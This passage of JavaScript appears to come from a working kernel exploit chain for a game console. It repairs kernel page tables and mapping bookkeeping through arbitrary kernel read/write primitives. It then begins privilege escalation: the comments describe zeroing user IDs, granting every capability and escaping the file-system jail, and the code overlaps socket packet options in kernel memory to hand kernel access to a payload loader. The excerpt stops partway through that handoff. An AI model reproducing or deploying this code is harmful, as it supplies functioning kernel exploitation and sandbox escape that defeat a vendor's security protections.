            /* the kernel's bookkeeping must have been read whole */
            if (pv.error || scan1 === null || chunkMore)
                throw new Error("krw-repair-incomplete-bookkeeping-" + (pv.error || "more-chunks"));

            /* A mapping the bookkeeping lists whose links are not as the kernel
             * checks them, found so in step 2 and found so again in step 3
             * (the bookkeeping read again whole in between), is in a state
             * the kernel would stop the console over when the process ends,
             * whichever way the table page is left: with the mapping, the
             * kernel looks the entry up in the page's list and does not find
             * it; without, the entry is there and the mapping is not. Such
             * an entry is taken out of the bookkeeping by hand, and nothing
             * of that is guessed. Only when
             *  - the entry is the last of its list (nothing after it),
             *  - the place before it is the head of the list: the head's last
             *    link names this entry, and the head lies in the page's own
             *    structure, which holds a place in memory for the page,
             *  - and nothing that looks like an entry is first in the list,
             * is the list made an empty one and the entry marked free, as the
             * kernel does it. Anything else is an error. */
            async function byHand(e, va, it, listed) {
                var was = it.bad && it.bad.filter(function (b) { return b.e === e && b.why === "links"; }).length > 0;
                var row = {entryHex: hex64(e), vaHex: hex64(va)}, nx, pr, atPrev, last, phys, chunk, idx, wa, wv, n3;
                if (!was) return {ok: false, why: "not-seen-before", row: row};
                if ((await krd64(e)) !== va) return {ok: false, why: "changed", row: row};
                nx = await krd64(e + 8n); pr = await krd64(e + 0x10n);
                if (nx !== 0n || !kptr(pr) || (pr & 7n) !== 0n) return {ok: false, why: "shape", row: row};
                atPrev = await krd64(pr); last = await krd64(pr + 8n); phys = await krd64(pr - 8n);
                row.atPrevHex = hex64(atPrev);
                row.lastHex = hex64(last);
                row.physHex = hex64(phys);
                if (last !== e + 8n) return {ok: false, why: "last-link", row: row};
                if (!placeOK(phys) || (phys & 0x3fffn) !== 0n) return {ok: false, why: "page-place", row: row};
                if (kptr(atPrev)) return {ok: false, why: "list-not-empty", row: row};
                /* read again: all of it, and the entry's chunk still lists it as in use */
                if ((await krd64(pr + 8n)) !== e + 8n || (await krd64(e + 0x10n)) !== pr ||
                        (await krd64(e + 8n)) !== 0n || (await krd64(e)) !== va)
                    return {ok: false, why: "changed", row: row};
                chunk = e & ~0x3fffn;
                idx = Number((e - chunk - 0x80n) / 0x18n);
                wa = chunk + 0x18n + BigInt(idx >> 6) * 8n;
                wv = await krd64(wa);
                if (((wv >> BigInt(idx & 63)) & 1n) !== 0n) return {ok: false, why: "already-free", row: row};
                for (n3 = 0; n3 < chunkList.length; n3 += 1)
                    if (chunkList[n3][0] === chunk) row.chunkHeadHex = hexN(chunkList[n3][1], 0, 0x18);
                try { row.pageHex = hexN(await kread(pr - 0x38n, 0x78), 0, 0x78); } catch (error) { row.pageHex = "unreadable"; }
                /* the last link of the list back at the list's own first place;
                 * then nothing first; then the entry free */
                await kwrite64(pr + 8n, pr);
                await kwrite64(pr, 0n);
                await kwrite64(wa, wv | (1n << BigInt(idx & 63)));
                row.after = [hex64(await krd64(pr)), hex64(await krd64(pr + 8n)), hex64(await krd64(wa))];
                if ((await krd64(pr)) !== 0n || (await krd64(pr + 8n)) !== pr) return {ok: false, why: "readback", row: row};
                /* the kernel's count of what the table page maps: one less only
                 * when it still counts this mapping (as many as the bookkeeping
                 * lists for the table page), and with it the count of all it maps */
                var ent2 = await ptUseCached(it.pt), c2, rc2;
                if (ent2 !== null && kptr(ent2) && (ent2 & 7n) === 0n) {
                    c2 = u32(await kread(ent2 + 0x28n, 4), 0);
                    row.count = c2;
                    if (c2 === listed) {
                        await kwrite32(ent2 + 0x28n, BigInt(c2 - 1));
                        rc2 = await krd64(pmapKva + 0x50n);
                        if (rc2 > 0n && rc2 < 0x400000n) await kwrite64(pmapKva + 0x50n, rc2 - 1n);
                        row.countSet = c2 - 1;
                    }
                }
                return {ok: true, row: row};
            }

            /* 2. each table page on its own: what the kernel's bookkeeping
             *    lists for it is put back into it. A mapping whose links do
             *    not check out is left out here and looked at again in
             *    step 3.
             *    The page is read before anything is written into it, and
             *    what was read is looked at before that: an image that holds
             *    entries the listing does not account for is not written into
             *    the page. A copy through the pipe may be the page read before
             *    (on the console about one copy in a hundred), and the two
             *    ways of a read agree on it when both last read one and the
             *    same page, as they do for the first table page after the
             *    bookkeeping was read. Written into the page, the bytes of
             *    that other page would be left in a table page, and nothing
             *    would tell but the last step's look (which is what the 470
             *    entries the bookkeeping did not list, in one table page in
             *    every pass, of one session look like). So, whenever the
             *    image holds such entries, the page is read again, through
             *    two entries of our page that were not used for the read
             *    before, and written only from an image that adds up: whole
             *    mappings of 16 KiB the kernel made meanwhile, there again,
             *    are the kernel's and stay; anything else, there three times
             *    and listed by no reading of the bookkeeping, is an error,
             *    and the page is left as it is for step 3, which puts its
             *    mapping back from a copy that adds up, or the run is not
             *    called repaired.
             *    What was written is read back through the entry it was
             *    written with (writePhys). Step 3 reads every table page
             *    again, both ways, and holds each mapping against what was
             *    written here; that stands in for the second two-way read
             *    every page was given in this step. */
            var survey = {missing: pv.missing, many: pv.many, linkBad: 0, alone: 0, sharedPages: 0, shared: [],
                chainBreaks: 0, placeJumps: 0, sample: []}, chainOf = [];
            /* of every region, what was read of the page at its start: nothing until it was */
            for (n4 = 0; n4 < ownKeys.length; n4 += 1) chainOf.push(null);
            for (var hj = 0; hj < ownKeys.length; hj += 1) {
                var st = {i: hj, page: ownKeys[hj], step: "table"}, it2 = plan2[hj], k6, tH = Date.now();
                try {
                    if (it2.why !== null) throw new Error(it2.why);
                    st.step = "read";
                    var ptPa2 = it2.pt, acc2 = ptPa2 === accessPa, ents2 = scan1.found[hj], page2, stray2, look2;
                    for (look2 = 0; look2 < 3; look2 += 1) {
                        page2 = await tableRead(ptPa2);
                        if (acc2) page2.set(accKeep, accessSlot * 8);
                        stray2 = strayOf(page2, ents2, acc2);
                        if (stray2.slots === 0) break;
                        /* whole mappings of the kernel's, there again: there */
                        if (look2 >= 1 && stray2.other === 0) break;
                    }
                    if (look2 > 0) {
                        rep.looksAgain = (rep.looksAgain || 0) + 1;
                        if (stray2.slots === 0) rep.staleImages = (rep.staleImages || 0) + 1;
                    }
                    if (stray2.other > 0) {
                        /* there three times: the bookkeeping is read again whole */
                        chunkList = null;
                        ents2 = (await pvScan()).found[hj];
                        stray2 = strayOf(page2, ents2, acc2);
                        if (stray2.other > 0) {
                            st.stray = Object.freeze({entries: stray2.other, first: stray2.first,
                                values: [hex64(u64(page2, stray2.first * 8)), hex64(u64(page2, stray2.first * 8 + 8))]});
                            it2.deferred = 1;
                            throw new Error("krw-pv-stray-" + stray2.other);
                        }
                        st.listedAgain = 1;
                    }
                    if (stray2.kernel > 0) st.kernel = stray2.kernel;
                    st.entries = ents2.length;
                    st.step = "entries";
                    var bad6 = [], first6 = null, badFirst6 = false;
                    for (k6 = 0; k6 < ents2.length; k6 += 1) {
                        var info6 = {}, why6 = await pvPut(page2, ents2[k6][0], ents2[k6][1], pteModel, info6);
                        if (why6 === null) {
                            it2.pas.push("ok");
                            it2.wrote[hex64(ents2[k6][0])] = [ents2[k6][1]].concat(
                                mappingAt(page2, Number((ents2[k6][1] >> 12n) & 0x1ffn) * 8));
                            if (ents2[k6][1] === owner[ownKeys[hj]] << 9n) first6 = info6;
                        }
                        else if (why6 === "gone") it2.gone = (it2.gone || 0) + 1;
                        else {
                            bad6.push({e: ents2[k6][0], va: ents2[k6][1], why: why6,
                                entryHex: hex64(ents2[k6][0]), vaHex: hex64(ents2[k6][1])});
                            if (ents2[k6][1] === owner[ownKeys[hj]] << 9n) badFirst6 = true;
                        }
                    }
                    /* what the page at the start of the region is: the shape of
                     * its list, and where it lies in memory (a survey made here
                     * of reads that are made anyway) */
                    if (first6 !== null) {
                        survey.alone += first6.alone;
                        if (first6.alone !== 1) {
                            survey.sharedPages += 1;
                            if (survey.shared.length < 4)
                                survey.shared.push(Object.freeze({page: ownKeys[hj], firstHex: first6.firstHex, prevHex: hex64(first6.prev),
                                    vas: await listVas(first6.prev)}));
                        }
                        chainOf[hj] = first6.next === 0n ? {pa: first6.place, obj: first6.obj, pidx: first6.pidx} :
                            {pa: 0n, obj: 0n, pidx: 0n, shared: 1};
                        if (hj < 2)
                            survey.sample.push(Object.freeze({region: ownKeys[hj], baseHex: hex64(owner[ownKeys[hj]] << 9n),
                                tableHex: hex64(plan2[hj].pt), entryHex: first6.entryHex, prevHex: hex64(first6.prev),
                                pageHex: first6.pageHex}));
                        st.shape = first6.alone === 1 ? "alone" : "shared";
                    } else if (badFirst6) survey.linkBad += 1;
                    st.step = "write";
                    await writePhys(ptPa2, page2);
                    if (bad6.length > 0) {
                        st.bad = bad6.slice(0, 3).map(function (b) { return Object.freeze({entryHex: b.entryHex, vaHex: b.vaHex, why: b.why}); });
                        if (bad6[0].why === "links") st.look = await pvWhy(bad6[0].e, bad6[0].va, "links");
                        it2.bad = bad6;
                        throw new Error("krw-pv-" + bad6[0].why + "-" + bad6.length);
                    }
                    it2.done = 1;
                    rep.restored += 1;
                    st.put = it2.pas.length;
                    st.gone = it2.gone || 0;
                    st.step = "done";
                    st.ms = Date.now() - tH;
                    await emit("HEAL-A", Object.freeze(st));
                } catch (error) {
                    st.error = errText(error);
                    st.ms = Date.now() - tH;
                    if (it2.deferred) rep.deferred = (rep.deferred || 0) + 1;
                    else {
                        rep.firstError = rep.firstError || st.error;
                        if (!it2.bad) rep.errors += 1;
                        else rep.linkBad = (rep.linkBad || 0) + 1;
                    }
                    await emit("HEAL-X", Object.freeze(st));
                }
            }
            /* the pages of consecutive regions must form a chain: one object,
             * places in it 2 MiB apart, and (as the kernel hands pages out one
             * after the other) places in memory 16 KiB apart; where they do
             * not is counted (and looked at again in step 3) */
            for (n4 = 1; n4 < ownKeys.length; n4 += 1) {
                var cA = chainOf[n4 - 1], cB = chainOf[n4];
                if (cA === null || cB === null || cA.shared === 1 || cB.shared === 1) continue;
                /* regions next to each other in address space */
                if (owner[ownKeys[n4]] - owner[ownKeys[n4 - 1]] !== 0x1000n) continue;
                if (cA.obj !== cB.obj || cB.pidx - cA.pidx !== 0x80n) survey.chainBreaks += 1;
                else if (cB.pa - cA.pa !== 0x4000n) survey.placeJumps += 1;
            }
            rep.survey = Object.freeze(survey);
            /* one table page of the audit that did not add up, for the log:
             * which page; what it holds beyond the listing (whole mappings of
             * the kernel's, and anything else); where those begin and what
             * stands there; and, when a mapping is there but not as step 2
             * wrote it, which mapping and what the bookkeeping said of it */
            function noteA(rowA, n3, stray, page, differs, why) {
                if (rowA.pages.length >= 12) { rowA.more = (rowA.more || 0) + 1; return; }
                rowA.pages.push(Object.freeze({i: n3, kernel: stray.kernel, other: stray.other, first: stray.first,
                    differs: differs < 0 ? null : differs, why: why || null,
                    values: stray.first < 0 ? [] : [hex64(u64(page, stray.first * 8)), hex64(u64(page, stray.first * 8 + 8))]}));
            }
            /* 3. the bookkeeping, read again whole: in every table page the
             *    mappings must be exactly those the bookkeeping lists.
             *    - a mapping listed and not there is put back (it was made
             *      by the kernel in the brief moment between the table page
             *      being read and written in step 2, or read and written
             *      here);
             *    - a mapping whose links did not check out in step 2 and
             *      still do not is taken out by hand;
             *    - a mapping step 2 put back must be there as it was written:
             *      the same place in memory and the same first three bits
             *      (whether the processor found the page used or written
             *      since is not looked at). Is it not, what the bookkeeping
             *      says of the mapping now is read both ways and checked as
             *      in step 2, and that must be what is there: so a mapping
             *      the kernel made anew is told from a table page that does
             *      not hold what the bookkeeping says;
             *    - anything else that does not add up is an error.
             *    An image that holds entries the bookkeeping does not list is
             *    never written into its table page, unless what it holds
             *    beyond the listing are whole mappings of 16 KiB the kernel
             *    made itself meanwhile (then it is the kernel's doing, listed
             *    at the next reading of the bookkeeping). Such an image may
             *    be a copy of another page (step 2), and so may one that
             *    holds a mapping of ours other than as it was written (a copy
             *    of the table page before holds the page before's mapping,
             *    places and all): the page is read again, through entries not
             *    used for the read before, and only what is there again is
             *    believed. In particular nothing is put back into an image
             *    that does not add up.
             *    Up to five times over, and from the second time on only the
             *    table pages that did not add up: again when the bookkeeping
             *    changed while it was read (the kernel mapped more pages of
             *    our regions between the first reading of the bookkeeping and
             *    the last in five of the thirty-one console sessions that
             *    have the PV row, by 13 to 140 pages). Not settled after the
             *    fifth time, the run is not called repaired, whatever was
             *    put back. */
            rep.left = 0;
            rep.extra = 0;
            try {
                var scan3, n3, k3, g3, e3, want, page3, pageW, why3, gone3, pass3, hand3, extra3 = 0, open3 = 0;
                var it3, acc3, stray3, look3, differs3, ok3, rowA, scratch3, wasGone3, written3, tA;
                rep.audit = [];
                for (pass3 = 0; pass3 < 5; pass3 += 1) {
                    gone3 = 0;
                    extra3 = 0;
                    open3 = 0;
                    tA = Date.now();
                    rowA = {pass: pass3 + 1, gone: 0, extra: 0, again: 0, pages: []};
                    rep.audit.push(rowA);
                    chunkList = null;
                    scan3 = await pvScan();
                    for (n3 = 0; n3 < ownKeys.length; n3 += 1) {
                        it3 = plan2[n3];
                        if (it3.why !== null || it3.pt === 0n || it3.checked === 1) continue;
                        acc3 = it3.pt === accessPa;
                        ok3 = true;
                        page3 = await tableRead(it3.pt);
                        /* read again while the image does not add up: four looks at most */
                        for (look3 = 0; ; look3 += 1) {
                            stray3 = strayOf(page3, scan3.found[n3], acc3);
                            differs3 = stray3.other > 0 ? -1 : differsFrom(page3, scan3.found[n3], it3.wrote);
                            if (stray3.slots === 0 && differs3 < 0) break;
                            /* whole mappings of the kernel's, there again: there */
                            if (look3 >= 1 && stray3.other === 0 && differs3 < 0) break;
                            if (look3 >= 3) break;
                            page3 = await tableRead(it3.pt);
                        }
                        if (look3 > 0) {
                            rowA.again += 1;
                            if (stray3.slots === 0 && differs3 < 0) rep.staleImages = (rep.staleImages || 0) + 1;
                        }
                        if (stray3.other > 0) {
                            /* what the listing does not account for, and still after being read again: nothing is written into the page from this image */
                            ok3 = false;
                            extra3 += stray3.slots;
                            noteA(rowA, n3, stray3, page3, -1, null);
                        } else {
                            if (differs3 >= 0) {
                                /* there, but not as step 2 wrote it */
                                for (k3 = 0; k3 < scan3.found[n3].length &&
                                        Number((scan3.found[n3][k3][1] >> 12n) & 0x1ffn) !== differs3; k3 += 1) {}
                                e3 = scan3.found[n3][k3];
                                scratch3 = new Uint8Array(0x1000);
                                why3 = await pvPut(scratch3, e3[0], e3[1], pteModel, null);
                                if (why3 === null && sameMapping(page3, differs3 * 8, mappingAt(scratch3, differs3 * 8))) {
                                    /* the kernel made the mapping anew: what the bookkeeping says is what is there */
                                    it3.wrote[hex64(e3[0])] = [e3[1]].concat(mappingAt(scratch3, differs3 * 8));
                                    rep.remade = (rep.remade || 0) + 1;
                                } else {
                                    ok3 = false;
                                    noteA(rowA, n3, stray3, page3, differs3, why3);
                                    if (why3 === "gone") { gone3 += 1; it3.checked = 0; open3 += 1; }    /* changed while read: looked at again */
                                    else {
                                        /* read four times and held against the bookkeeping: an error, not a change meanwhile */
                                        rep.errors += 1;
                                        rep.left += 1;
                                        rep.firstError = rep.firstError || ("krw-pv-differs-" + n3 + "-" + differs3);
                                        it3.checked = 1;
                                    }
                                    continue;
                                }
                            }
                            pageW = null;
                            want = {};
                            wasGone3 = gone3;
                            for (k3 = 0; k3 < scan3.found[n3].length; k3 += 1) {
                                e3 = scan3.found[n3][k3];
                                g3 = Number((e3[1] >> 12n) & 0x1ffn);
                                want[g3 >> 2] = 1;
                                if ((u64(page3, g3 * 8) & 5n) === 5n && (u64(page3, (g3 + 3) * 8) & 5n) === 5n) continue;
                                /* listed, and not (or not whole) in the table page */
                                why3 = await pvPut(page3, e3[0], e3[1], pteModel, null);
                                if (why3 === null) {
                                    pageW = page3;
                                    rep.putBack = (rep.putBack || 0) + 1;
                                    it3.wrote[hex64(e3[0])] = [e3[1]].concat(mappingAt(page3, g3 * 8));
                                }
                                else if (why3 === "gone") gone3 += 1;    /* changed while read: looked at again */
                                else if (why3 === "links" && it3.bad) {
                                    hand3 = await byHand(e3[0], e3[1], it3, scan3.found[n3].length);
                                    (rep.byHandRows = rep.byHandRows || []).push(hand3.row);
                                    if (hand3.ok) { it3.done = 2; rep.byHand = (rep.byHand || 0) + 1; }
                                    else {
                                        rep.errors += 1;
                                        rep.left += 1;
                                        rep.firstError = rep.firstError || ("krw-pv-by-hand-" + hand3.why);
                                    }
                                } else {
                                    rep.errors += 1;
                                    rep.left += 1;
                                    rep.firstError = rep.firstError || ("krw-pv-again-" + why3);
                                }
                            }
                            if (it3.done === 2) {
                                /* the entries taken out by hand are no longer listed: nothing may be in their place */
                                for (k3 = 0; k3 < it3.bad.length; k3 += 1) delete want[Number((it3.bad[k3].va >> 12n) & 0x1fcn) >> 2];
                            }
                            if (pageW !== null) {
                                await writePhys(it3.pt, page3);
                                written3 = page3;
                                page3 = await tableRead(it3.pt);
                                /* what was written must be there again (the processor's two bits aside);
                                 * something came or went after the write: looked at again */
                                if (!sameAside(page3, written3)) ok3 = false;
                            }
                            stray3 = strayOf(page3, scan3.found[n3], acc3, want);
                            if (stray3.slots > 0) {
                                /* whole mappings of the kernel's made since the bookkeeping was read, or
                                 * what the listing does not account for: both are looked at again */
                                ok3 = false;
                                extra3 += stray3.slots;
                                noteA(rowA, n3, stray3, page3, -1, null);
                            }
                            if (gone3 !== wasGone3) ok3 = false;
                            /* a page step 2 left alone (its image did not add up): put back here and found in order, it counts as restored */
                            if (ok3 && it3.deferred === 1) { it3.deferred = 0; it3.done = 1; rep.restored += 1; }
                        }
                        it3.checked = ok3 ? 1 : 0;
                        if (!ok3) open3 += 1;
                    }
                    rep.entriesAfter = scan3.inRange;
                    rep.extra = extra3;
                    rowA.gone = gone3;
                    rowA.extra = extra3;
                    rowA.open = open3;
                    rowA.ms = Date.now() - tA;
                    /* what did not add up may be a mapping made or taken away by the kernel
                     * between the bookkeeping being read and the table page: only those
                     * table pages are looked at again */
                    if (open3 === 0) break;
                }
                for (n3 = 0; n3 < rep.audit.length; n3 += 1) {
                    Object.freeze(rep.audit[n3].pages);
                    Object.freeze(rep.audit[n3]);
                }
                rep.audit = Object.freeze(rep.audit);
                rep.passes = pass3 + 1;
                if (open3 !== 0) {
                    rep.errors += 1;
                    rep.firstError = rep.firstError || (gone3 !== 0 || extra3 !== 0 ?
                        "krw-pv-changing-" + gone3 + "-" + extra3 : "krw-pv-changing-again-" + open3);
                }
            } catch (error) {
                rep.errors += 1;
                rep.firstError = rep.firstError || "again: " + errText(error);
            }
            if (rep.left !== 0 || rep.extra !== 0) {
                rep.errors += 1;
                rep.firstError = rep.firstError || ("krw-pv-left-" + rep.left + "-" + rep.extra);
            }
            if (rep.unstable) {
                rep.errors += 1;
                rep.firstError = rep.firstError || "krw-read-unstable";
            }
            rep.oddReads = oddReads;
            /* our own page through the driver's entry: read as a whole,
             * written as a whole (the copy the kernel makes; what was written
             * is read again) */
            async function selfRead() {
                var rdS = await rUser(vP, 0x1000);
                if (!rdS.ok) throw new Error("krw-self-read-" + rdS.why);
                return rdS.bytes;
            }
            async function selfWrite(page) {
                var wS = await wUser(vP, page);
                if (!wS.ok) throw new Error("krw-self-write-" + wS.why);
            }
            /* 4. Pages of the helper region the kernel mapped meanwhile. An
             *    access through an entry of ours made the kernel map the page
             *    of 16 KiB the entry lies in (the kernel maps whole pages of
             *    16 KiB: four entries), so that page is the kernel's: what it
             *    asks of the table page when the process ends is a valid
             *    entry, so the kernel's mapping is put back into the four
             *    entries as its bookkeeping says, and left there. Again and
             *    again until no new one turns up between one look and the
             *    next. Runs right before the close. */
            var kernelKept = {};
            async function helperGiveBack() {
                var roundH, pageH, scanH, nH, kH, vH, vasH, eH, whyH, ksKeys, backH, keptH = {}, unH;
                rep.helperPages = 0;
                rep.helperRounds = 0;
                try {
                    for (roundH = 0; roundH < 8; roundH += 1) {
                        ksKeys = Object.keys(kernelSlots);
                        if (ksKeys.length === 0) break;
                        if (ksKeys.length > 64) {
                            /* more than a few: not to be done one by one with
                             * what is left of the copies through the pipe */
                            rep.helperFailed = (rep.helperFailed || 0) + 1;
                            rep.firstError = rep.firstError || "krw-helper-pages-many-" + ksKeys.length;
                            break;
                        }
                        chunkList = null;
                        scanH = await pvScan();
                        /* the helper page is read through the driver's entry
                         * (read through its own entries it differs from
                         * itself at the entries the reads go through) */
                        pageH = await selfRead();
                        for (nH = 0; nH < ksKeys.length; nH += 1) {
                            kH = kernelSlots[ksKeys[nH]];
                            vasH = Object.keys(kH.vas);
                            kH.kept = 0;
                            if (vasH.length !== 1) {
                                rep.helperConflicts = (rep.helperConflicts || 0) + 1;
                                continue;
                            }
                            eH = scanH.helper[vasH[0]];
                            if (eH === undefined) { kH.gone = 1; continue; }
                            whyH = await pvPut(pageH, eH, BigInt(vasH[0]), pteModel);
                            if (whyH === null) { kH.kept = 1; kH.bytes = pageH.subarray(kH.four * 32, kH.four * 32 + 32); }
                            else {
                                rep.helperFailed = (rep.helperFailed || 0) + 1;
                                rep.firstError = rep.firstError || ("krw-helper-page-" + whyH);
                            }
                        }
                        await selfWrite(pageH);
                        backH = await selfRead();
                        if (!sameBytes(backH, pageH)) throw new Error("krw-helper-table");
                        rep.helperRounds += 1;
                        if (Object.keys(kernelSlots).length === ksKeys.length) break;
                    }
                    /* the kernel mapped more of them in the last round than this loop has
                     * rounds for: those were never looked at, and nothing of them was put
                     * back or given up. They are not passed over in silence (in the model
                     * the kernel's own check at the end of the process finds what they leave):
                     * the run is not called repaired (found in review) */
                    if (Object.keys(kernelSlots).length !== ksKeys.length) {
                        rep.helperFailed = (rep.helperFailed || 0) + 1;
                        rep.firstError = rep.firstError || "krw-helper-pages-rounds";
                    }
                    for (nH = 0; nH < ksKeys.length; nH += 1) {
                        kH = kernelSlots[ksKeys[nH]];
                        if (kH.kept !== 1 && !kH.gone) {
                            rep.helperFailed = (rep.helperFailed || 0) + 1;
                            rep.firstError = rep.firstError || "krw-helper-page-left";
                            continue;
                        }
                        if (kH.kept !== 1) continue;
                        rep.helperPages += 1;
                        /* The kernel's mapping is in place again, and its
                         * bookkeeping says so: the kernel is asked to give
                         * the page up itself (that one page of the region is
                         * unmapped the way any page is: mapping and
                         * bookkeeping go together). Left in place, a page of
                         * one of the other parts could not be given up when
                         * the region ends: the kernel reaches such a part
                         * only through the entry that puts our table page
                         * under it, and that entry is made empty when our
                         * own page is closed. */
                        vasH = Object.keys(kH.vas);
                        unH = await call(SYS.munmap, [BigInt(vasH[0]), 0x4000n]);
                        if (unH.ok && unH.rawReturn === 0n) {
                            kH.unmapped = 1;
                            rep.helperUnmapped = (rep.helperUnmapped || 0) + 1;
                            continue;
                        }
                        if (kH.part !== 0) {
                            rep.helperFailed = (rep.helperFailed || 0) + 1;
                            rep.firstError = rep.firstError || ("krw-helper-page-kept-part-" + kH.part);
                        }
                        keptH[kH.four] = kH.bytes;
                    }
                    kernelKept = keptH;
                    rep.helperKept = Object.keys(keptH).length;
                    rep.accessChecks = accessChecks;
                    rep.accessChanged = accessChanged;
                    rep.accessExamples = accessExamples;
                } catch (error) {
                    rep.errors += 1;
                    rep.firstError = rep.firstError || ("krw-helper-pages: " + errText(error));
                }
            }
            /* ---- root ----
             * The process's credential: who it is. What every public payload
             * does, with the offsets they all carry (the same from 1.00 to
             * 14.22): user, real user and saved user 0; one group, the root
             * group; the authorisation id of the system's core; every
             * capability; the first attribute byte's top bit. Then out of
             * the file sandbox: the root and the jail directory of the
             * process's descriptors both become the system's root directory,
             * and the restrictions the dynamic loader keeps are lifted. */
            function put32(buf, off, v) { buf[off] = v & 255; buf[off + 1] = (v >>> 8) & 255; buf[off + 2] = (v >>> 16) & 255; buf[off + 3] = (v >>> 24) & 255; }
            function put64(buf, off, v) { var u = BigInt.asUintN(64, v), t; for (t = 0n; t < 8n; t += 1n) buf[off + Number(t)] = Number((u >> (t * 8n)) & 0xffn); }
            function kptr(v) { return v >= 0xffff800000000000n && v < 0xffffffffffffffffn; }
            var procVa = chain.procVa !== 0n ? chain.procVa : 0n, credVa = 0n, oProc = 0n, rt = {stage: "process"};
            /* A word written into kernel memory from here on is read back
             * (both ways) and written again while it is not there as
             * written. A copy the kernel makes now and then gives other
             * bytes than those given it. */
            async function putBack(kva, value, width) {
                var t, got;
                for (t = 0; t < 4; t += 1) {
                    try {
                        if (width === 8) await kwrite64(kva, value); else await kwrite32(kva, value);
                        got = await kread2(kva, 8);
                        if (width === 8 ? u64(got, 0) === value : BigInt(u32(got, 0)) === value) return 1;
                    } catch (error) {}
                }
                return 0;
            }

            /* Build the six-field ABI consumed by the official payload SDK.
             * These are fresh objects, separate from the pipe and driver
             * object used by this exploit.  The socket layout and marker are
             * the same ones used by ps5-payload-dev/elfldr itself. */
            async function makeElfldrHandoff() {
                var scratch = OFF.buf + 0x800, first = Number(base + BigInt(scratch));
                var live = {fds: [], overlap: 0, countMasterChanged: 0,
                    countVictimChanged: 0, closed: 0};
                function scratch32(off, value) {
                    view.setUint32(first + off, value >>> 0, true);
                }
                async function newSocket() {
                    var r = await call(SYS.socket, [28n, 2n, 17n]);
                    if (!r.ok || r.rawReturn < 0n || r.rawReturn > 0x7fffffffn)
                        throw new Error("elfldr-socket-" + (r.ok ? hex64(r.rawReturn) : r.errno));
                    var s = Number(r.rawReturn);
                    live.fds.push(s);
                    return s;
                }
                async function fileData(table, count, number, label) {
                    if (number < 0 || number >= count)
                        throw new Error("elfldr-" + label + "-fd-range-" + number + "-" + count);
                    var slot = table + 8n + BigInt(number) * 0x30n;
                    var file = await krd64(slot);
                    if (!kptr(file) || (file & 7n) !== 0n)
                        throw new Error("elfldr-" + label + "-file-" + hex64(file));
                    var data = await krd64(file);
                    if (!kptr(data) || (data & 7n) !== 0n)
                        throw new Error("elfldr-" + label + "-data-" + hex64(data));
                    return {slot: slot, file: file, data: data};
                }
                async function socketParts(table, count, number, label) {
                    var f = await fileData(table, count, number, label);
                    var pcb = await krd64(f.data + 0x18n);
                    if (!kptr(pcb) || (pcb & 7n) !== 0n)
                        throw new Error("elfldr-" + label + "-pcb-" + hex64(pcb));
                    var pktopts = await krd64(pcb + 0x120n);
                    if (!kptr(pktopts) || (pktopts & 7n) !== 0n)
                        throw new Error("elfldr-" + label + "-pktopts-" + hex64(pktopts));
                    f.pcb = pcb;
                    f.pktopts = pktopts;
                    f.count = u32(await kread2(f.data, 4), 0);
                    if (f.count < 1 || f.count >= 0x100000)
                        throw new Error("elfldr-" + label + "-so-count-" + f.count);
                    return f;
                }
                try {
                    if (!kptr(fdVa)) throw new Error("elfldr-filedesc-unavailable");
                    var table = await krd64(fdVa);
                    if (!kptr(table) || (table & 7n) !== 0n)
                        throw new Error("elfldr-fd-table-" + hex64(table));
                    var count = u32(await kread2(table, 4), 0);
                    if (count < 4 || count > 0x100000)
                        throw new Error("elfldr-fd-count-" + count);

                    bytes.fill(0, first, first + 0x100);
                    var master = await newSocket();
                    /* cmsghdr: {len=20, level=IPv6, type=TCLASS}, padded to
                     * 24 bytes, through IPV6_2292PKTOPTIONS. */
                    scratch32(0x00, 20);
                    scratch32(0x04, 41);
                    scratch32(0x08, 61);
                    var so = await call(SYS.setsockopt,
                        [master, 41n, 25n, at(scratch), 24n]);
                    if (!so.ok || so.rawReturn !== 0n)
                        throw new Error("elfldr-master-setsockopt-" + (so.ok ? hex64(so.rawReturn) : so.errno));

                    var victim = await newSocket();
                    bytes.fill(0, first + 0x40, first + 0x40 + 0x14);
                    so = await call(SYS.setsockopt,
                        [victim, 41n, 46n, at(scratch + 0x40), 0x14n]);
                    if (!so.ok || so.rawReturn !== 0n)
                        throw new Error("elfldr-victim-setsockopt-" + (so.ok ? hex64(so.rawReturn) : so.errno));

                    /* Descriptor growth may replace the table.  Resolve only
                     * through the table that owns these newly allocated fds. */
                    table = await krd64(fdVa);
                    if (!kptr(table) || (table & 7n) !== 0n)
                        throw new Error("elfldr-fd-table-after-sockets-" + hex64(table));
                    count = u32(await kread2(table, 4), 0);
                    if (count < 4 || count > 0x100000)
                        throw new Error("elfldr-fd-count-after-sockets-" + count);
                    var m = await socketParts(table, count, master, "master");
                    var v = await socketParts(table, count, victim, "victim");
                    live.master = master;
                    live.victim = victim;
                    live.masterSocket = m.data;
                    live.victimSocket = v.data;
                    live.masterPktopts = m.pktopts;
                    live.victimPktopts = v.pktopts;
                    live.masterCount = m.count;
                    live.victimCount = v.count;
                    live.masterPktinfo = await krd64(m.pktopts + 0x10n);
                    live.victimPktinfo = await krd64(v.pktopts + 0x10n);
                    live.masterTclass = u32(await kread2(m.pktopts + 0xc0n, 4), 0);

                    /* Mark each target dirty before the first write attempt.
                     * putBack() can write successfully yet lose every
                     * readback; cleanup must still restore the saved value. */
                    live.countMasterChanged = 1;
                    if ((await putBack(m.data, BigInt(m.count + 1), 4)) !== 1)
                        throw new Error("elfldr-master-count-readback");
                    live.countVictimChanged = 1;
                    if ((await putBack(v.data, BigInt(v.count + 1), 4)) !== 1)
                        throw new Error("elfldr-victim-count-readback");
                    live.overlap = 1;
                    if ((await putBack(m.pktopts + 0x10n, v.pktopts + 0x10n, 8)) !== 1)
                        throw new Error("elfldr-overlap-readback");
                    if ((await putBack(m.pktopts + 0xc0n, 0x13370000n, 4)) !== 1)
                        throw new Error("elfldr-marker-readback");

                    bytes.fill(0, first + 0x80, first + 0x88);
                    var pr = await call(SYS.pipe2, [at(scratch + 0x80), 0n]);
                    if (!pr.ok || pr.rawReturn !== 0n)
                        throw new Error("elfldr-pipe2-" + (pr.ok ? hex64(pr.rawReturn) : pr.errno));
                    var pipeR2 = view.getInt32(first + 0x80, true);
                    var pipeW2 = view.getInt32(first + 0x84, true);
                    if (pipeR2 < 0 || pipeW2 < 0 || pipeR2 === pipeW2)
                        throw new Error("elfldr-pipe-fds");
                    live.pipeR = pipeR2;
                    live.pipeW = pipeW2;
                    live.fds.push(pipeR2, pipeW2);
                    table = await krd64(fdVa);
                    if (!kptr(table) || (table & 7n) !== 0n)
